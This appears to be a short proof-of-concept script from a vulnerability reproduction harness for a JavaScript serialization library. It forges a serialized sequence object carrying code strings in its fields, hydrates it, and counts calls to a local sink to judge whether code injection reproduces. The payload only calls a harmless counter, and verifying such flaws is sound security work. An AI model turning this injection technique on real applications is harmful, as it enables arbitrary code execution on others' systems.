// Variant 1 — forged sequence via serialize() + hydrate (same surface as the
// primary PoC, kept as an explicit variant). reproduced/not_reproduced/inconclusive.
import { mk, verdict, benignHealthy, hydrateExpr, classify } from "../attack_lib.mjs";
const [, , bundle, marker] = process.argv;
if (!bundle) verdict("inconclusive", null);
let lib;
try { lib = await import(bundle); } catch { verdict("inconclusive", null); }
if (!benignHealthy(lib)) verdict("inconclusive", null);
let n = 0; const sink = () => { n++; return 1; };
const p = mk({ __SEROVAL_SEQUENCE__: true, v: [1], t: "(sink())", d: "(sink())" });
let rt = false;
try {
  const v = hydrateExpr(lib.serialize(p), sink);
  rt = JSON.stringify(v) === JSON.stringify(p);
} catch (e) { console.error("v1 hydrate err:", e && e.message); }
verdict(classify(n, rt), marker);
